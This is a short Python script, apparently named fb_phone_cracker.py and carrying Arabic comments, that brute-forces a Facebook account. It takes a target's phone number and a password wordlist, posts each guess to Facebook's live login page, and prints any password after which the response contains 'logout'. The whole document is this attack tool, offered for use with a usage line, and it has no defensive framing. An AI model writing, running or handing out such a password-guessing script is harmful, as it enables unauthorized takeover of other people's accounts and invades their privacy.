import requests
import sys

def crack_facebook_phone(phone_number, wordlist):
    headers = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
    }
    
    try:
        with open(wordlist, 'r', encoding='utf-8') as f:
            for password in f:
                pw = password.strip()
                if not pw:
                    continue
                
                # تحويل رقم الهاتف إلى صيغة Facebook المقبولة عادةً (بدون + أو مسافات)
                clean_phone = ''.join(filter(str.isdigit, phone_number))
                
                payload = {
                    "email": clean_phone,
                    "pass": pw,
                    "login": " Masuk"
                }
                
                response = requests.post("https://www.facebook.com/login.php", data=payload, headers=headers, timeout=10)
                
                # التحقق من النجاح (وجود كلمة logout تدل على دخول ناجح عادةً)
                if "logout" in response.text or "logout.php" in response.url:
                    print(f"[+] Password Found: {pw}")
                    return pw
                    
    except Exception as e:
        print(f"Error: {e}")
    return None

if __name__ == "__main__":
    if len(sys.argv) != 3:
        print("Usage: python fb_phone_cracker.py <phone_number> <wordlist.txt>")
        sys.exit(1)
    
    target_phone = sys.argv[1]
    wordlist_file = sys.argv[2]
    print(f"[*] Starting attack on {target_phone}...")
    crack_facebook_phone(target_phone, wordlist_file)
